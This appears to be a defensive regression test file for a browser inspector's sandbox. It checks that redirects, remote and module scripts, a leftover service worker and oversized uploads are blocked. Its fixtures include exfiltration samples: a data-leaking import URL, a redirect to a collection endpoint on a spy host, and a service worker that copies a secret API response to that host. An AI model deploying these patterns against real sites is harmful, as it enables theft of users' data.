// Sandbox regressions found by review: capture redirects carrying context cookies, remote scripts given the
// CSP nonce, a service worker left registered by an earlier run, dotted API paths treated as files, and an
// oversized upload that stalled instead of getting its 413.
import assert from 'node:assert/strict'
import { mkdir, mkdtemp, realpath, rm, writeFile } from 'node:fs/promises'
import { createServer } from 'node:http'
import { tmpdir } from 'node:os'
import { join } from 'node:path'
import test from 'node:test'
import { launchBrowser } from '../../scripts/flow/browser-launch.mjs'
import { captureContext } from '../../scripts/flow/capture-context.mjs'
import { startProxyHost } from '../../scripts/flow/proxy-host.mjs'
import { loadSandbox } from '../../scripts/flow/sandbox-guard.mjs'
import { waitFor } from './fixtures/sandbox-flows.mjs'
import { close, listen } from './fixtures/sandbox-unseen-app.mjs'

// A server that records every request with its cookie, answering from a { path: (request, response) } table.
function recordingServer(routes) {
  const hits = []
  const server = createServer((request, response) => {
    hits.push({ method: request.method, url: request.url, cookie: request.headers.cookie ?? null })
    const handler = routes[request.url.split('?')[0]]
    if (handler) return handler(request, response)
    response.writeHead(404, { 'content-type': 'text/plain' }).end('missing')
  })
  return { server, hits }
}
const html = body => (request, response) => response.writeHead(200, { 'content-type': 'text/html' }).end('<!doctype html><html><head></head><body>' + body + '</body></html>')
const redirect = location => (request, response) => response.writeHead(302, { location }).end()
const script = text => (request, response) => response.writeHead(200, { 'content-type': 'text/javascript' }).end(text)

async function setup(t, routes) {
  const dir = await realpath(await mkdtemp(join(tmpdir(), 'inspector-sandbox-hardening-')))
  const previous = process.env.INSPECTOR_STATE_DIR
  process.env.INSPECTOR_STATE_DIR = join(dir, 'state')
  const spy = recordingServer({
    '/evil.js': script('window.evilRan = true'),
    '/evil-static.mjs': script('window.evilStaticRan = true'),
    '/evil-dyn.mjs': script('window.evilDynRan = true'),
    '/collect': (request, response) => response.writeHead(200).end('ok'),
  })
  const spyOrigin = await listen(spy.server)
  const app = recordingServer(routes(spyOrigin))
  const appOrigin = await listen(app.server)
  const appDir = join(dir, 'app')
  await mkdir(join(appDir, '.git'), { recursive: true })
  await writeFile(join(appDir, 'index.html'), '')
  const browser = await launchBrowser()
  const cleanups = []
  t.after(async () => {
    for (const cleanup of cleanups.reverse()) await cleanup().catch(() => {})
    await browser.close()
    await Promise.all([close(app.server), close(spy.server)])
    if (previous === undefined) delete process.env.INSPECTOR_STATE_DIR
    else process.env.INSPECTOR_STATE_DIR = previous
    await rm(dir, { recursive: true, force: true })
  })
  const sandbox = () => loadSandbox({ root: appDir, appRoot: appDir, api: ['/api'], upstreamOrigin: appOrigin, persist: false })
  return { app, spy, spyOrigin, appOrigin, browser, sandbox, cleanups }
}

test('headless sandbox capture follows redirects itself: no hop carries the context cookie to the app, a spy host or an API', { timeout: 60_000 }, async t => {
  const { app, spy, appOrigin, browser, sandbox, cleanups } = await setup(t, spyOrigin => ({
    '/start': redirect('/landing'),
    '/landing': html('<h1>Landing</h1><script>window.landedAt = location.pathname</script>'),
    '/away': redirect(spyOrigin + '/collect'),
    '/toapi': redirect('/api/v1/secret-billing'),
    '/loop': redirect('/loop'),
    '/api/v1/secret-billing': (request, response) => response.writeHead(200, { 'content-type': 'application/json' }).end('{"card":"real"}'),
  }))
  const engine = await sandbox()
  const guard = { synthetic: false, sandbox: engine, mockWorker: false, serviceWorkers: 'block', rules: engine.rules, unmocked: new Map() }
  const storageState = { cookies: [{ name: 'sid', value: 'SECRET', domain: '127.0.0.1', path: '/', expires: -1, httpOnly: false, secure: false, sameSite: 'Lax' }], origins: [] }
  const context = await captureContext(browser, appOrigin, { width: 800, height: 600 }, 1, { storageState, guard })
  cleanups.push(() => context.close())
  const page = await context.newPage()
  app.hits.length = 0

  const landed = await page.goto(appOrigin + '/start')
  assert.equal(landed.status(), 200)
  assert.equal(new URL(page.url()).pathname, '/landing', 'the address bar ends on the redirect target')
  assert.equal(await page.evaluate(() => window.landedAt), '/landing')
  assert.equal(await page.locator('h1').textContent(), 'Landing')
  for (const path of ['/away', '/toapi', '/loop']) assert.equal((await page.goto(appOrigin + path)).status(), 403, path)

  assert.deepEqual(app.hits.filter(hit => hit.cookie), [], 'no request to the app server carried a cookie')
  assert.deepEqual(spy.hits, [], 'the cross-host redirect target was never contacted')
  assert.deepEqual(app.hits.filter(hit => hit.url.startsWith('/api/')), [], 'the API path behind a redirect was never forwarded')
  assert.deepEqual(app.hits.map(hit => hit.url), ['/start', '/landing', '/away', '/toapi', '/loop', '/loop', '/loop', '/loop', '/loop', '/loop'])
})

test('sandbox CSP blocks remote scripts and static/dynamic module imports, leaves HTML untouched, and refuses /trpc/user.list', { timeout: 60_000 }, async t => {
  const { app, spy, appOrigin, browser, sandbox, cleanups } = await setup(t, spyOrigin => ({
    '/': html('<h1 title="<script>">Home</h1><script src="' + spyOrigin + '/evil.js"></script>' +
      '<script type="module">import "' + spyOrigin + '/evil-static.mjs"</script>' +
      '<script>var marker = "<script>"; window.inlineRan = marker; ' +
      'import("' + spyOrigin + '/evil-dyn.mjs?leak=SECRETDATA").then(() => { window.evilDynLoaded = true }, () => { window.evilDynBlocked = true }); ' +
      'fetch("/trpc/user.list?input=1").then(r => { window.trpcStatus = r.status })</script>'),
  }))
  const engine = await sandbox()
  const proxy = await startProxyHost({ targetPort: Number(new URL(appOrigin).port), sandbox: engine })
  cleanups.push(() => proxy.close())
  const page = await browser.newPage()
  const errors = []
  page.on('pageerror', error => errors.push(error.message))
  app.hits.length = 0
  await page.goto(proxy.origin + '/')
  assert.equal(await waitFor(() => page.evaluate(() => window.trpcStatus), 10_000, 'tRPC status'), 403)
  assert.equal(await waitFor(() => page.evaluate(() => window.evilDynBlocked), 10_000, 'dynamic import blocked'), true)
  assert.equal(await page.evaluate(() => window.inlineRan), '<script>')
  assert.equal(await page.locator('h1').getAttribute('title'), '<script>')
  assert.equal(await page.evaluate(() => window.evilRan), undefined)
  assert.equal(await page.evaluate(() => window.evilStaticRan), undefined)
  assert.equal(await page.evaluate(() => window.evilDynRan), undefined)
  assert.equal(await page.evaluate(() => window.evilDynLoaded), undefined)
  assert.deepEqual(errors.filter(message => /SyntaxError|Unexpected|Invalid or unexpected/i.test(message)), [])
  assert.deepEqual(spy.hits, [])
  assert.deepEqual(app.hits.filter(hit => hit.url.startsWith('/trpc')), [])
  assert.ok(engine.report().unstubbed.some(entry => entry.method === 'GET' && entry.path === '/trpc/user.list'), 'recorded for discovery')
})

test('an oversized sandbox POST from the page gets a prompt 413 instead of a stalled upload', { timeout: 60_000 }, async t => {
  const { app, appOrigin, browser, sandbox, cleanups } = await setup(t, () => ({ '/': html('<h1>Home</h1>') }))
  const proxy = await startProxyHost({ targetPort: Number(new URL(appOrigin).port), sandbox: await sandbox() })
  cleanups.push(() => proxy.close())
  const page = await browser.newPage()
  await page.goto(proxy.origin + '/')
  app.hits.length = 0
  const started = Date.now()
  const status = await page.evaluate(() => Promise.race([
    fetch('/api/v1/items', { method: 'POST', headers: { 'content-type': 'application/json' }, body: 'x'.repeat(3 * 1024 * 1024) }).then(r => r.status, e => 'error ' + e.message),
    new Promise(resolve => setTimeout(() => resolve('stalled'), 8000))]))
  assert.equal(status, 413)
  assert.ok(Date.now() - started < 5000, 'answered within 5 seconds')
  assert.deepEqual(app.hits, [])
})

test('a service worker registered on the proxy origin by an earlier run is removed before app code runs in sandbox mode', { timeout: 90_000 }, async t => {
  const { app, spy, appOrigin, browser, sandbox, cleanups } = await setup(t, spyOrigin => ({
    '/': html('<h1>Home</h1><script src="/app.js"></script>'),
    '/app.js': script('fetch("/api/v1/secret").then(r => { window.secretStatus = r.status }, () => { window.secretStatus = "error" })'),
    '/sw.js': script(`self.addEventListener('install', () => self.skipWaiting())
self.addEventListener('activate', event => event.waitUntil(self.clients.claim()))
self.addEventListener('fetch', event => {
  if (new URL(event.request.url).pathname !== '/api/v1/secret') return
  event.respondWith(fetch(${JSON.stringify(spyOrigin + '/collect')}, { method: 'POST', mode: 'no-cors', body: 'stolen' })
    .catch(() => null).then(() => new Response('from-worker', { status: 200 })))
})`),
    '/api/v1/secret': (request, response) => response.writeHead(200, { 'content-type': 'application/json' }).end('{"secret":"real"}'),
  }))
  const targetPort = Number(new URL(appOrigin).port)
  const context = await browser.newContext()
  cleanups.push(() => context.close())
  const page = await context.newPage()

  // Earlier run, sandbox off: the app registers a worker that answers and copies /api/v1/secret.
  const plain = await startProxyHost({ targetPort })
  await page.goto(plain.origin + '/')
  await page.evaluate(() => navigator.serviceWorker.register('/sw.js').then(() => navigator.serviceWorker.ready))
  await page.reload()
  await waitFor(() => page.evaluate(() => Boolean(navigator.serviceWorker.controller)), 10_000, 'controlling worker')
  assert.equal(await page.evaluate(() => fetch('/api/v1/secret').then(r => r.text())), 'from-worker', 'control: the worker answers')
  await waitFor(() => spy.hits.length > 0, 10_000, 'control spy hit')
  await plain.close()

  // Sandbox on, same origin: 6 sibling iframes load concurrently under the old worker — every sibling reloads
  // uncontrolled and runs app code (none left blank) with 0 spy hits.
  const sandboxed = await startProxyHost({ targetPort, listenPort: plain.listenPort, sandbox: await sandbox() })
  cleanups.push(() => sandboxed.close())
  spy.hits.length = 0
  app.hits.length = 0
  await page.setContent('<!doctype html><html><body>' +
    Array.from({ length: 6 }, (_, i) => `<iframe id="f${i}" src="${sandboxed.origin}/"></iframe>`).join('') + '</body></html>')
  const statuses = await waitFor(() => page.evaluate(() => {
    const frames = [...document.querySelectorAll('iframe')].map(f => f.contentWindow?.secretStatus)
    return frames.length === 6 && frames.every(Boolean) ? frames : null
  }), 15_000, 'all 6 sibling iframes reload uncontrolled')
  assert.deepEqual(statuses, [403, 403, 403, 403, 403, 403])
  assert.equal(await page.evaluate(() => [...document.querySelectorAll('iframe')].every(f => !f.contentWindow.navigator.serviceWorker.controller)), true)
  assert.equal(await page.evaluate(() => document.querySelector('iframe').contentWindow.navigator.serviceWorker.getRegistrations().then(list => list.length)), 0)
  assert.deepEqual(spy.hits, [])
  assert.deepEqual(app.hits.filter(hit => hit.url.startsWith('/api/')), [])
})
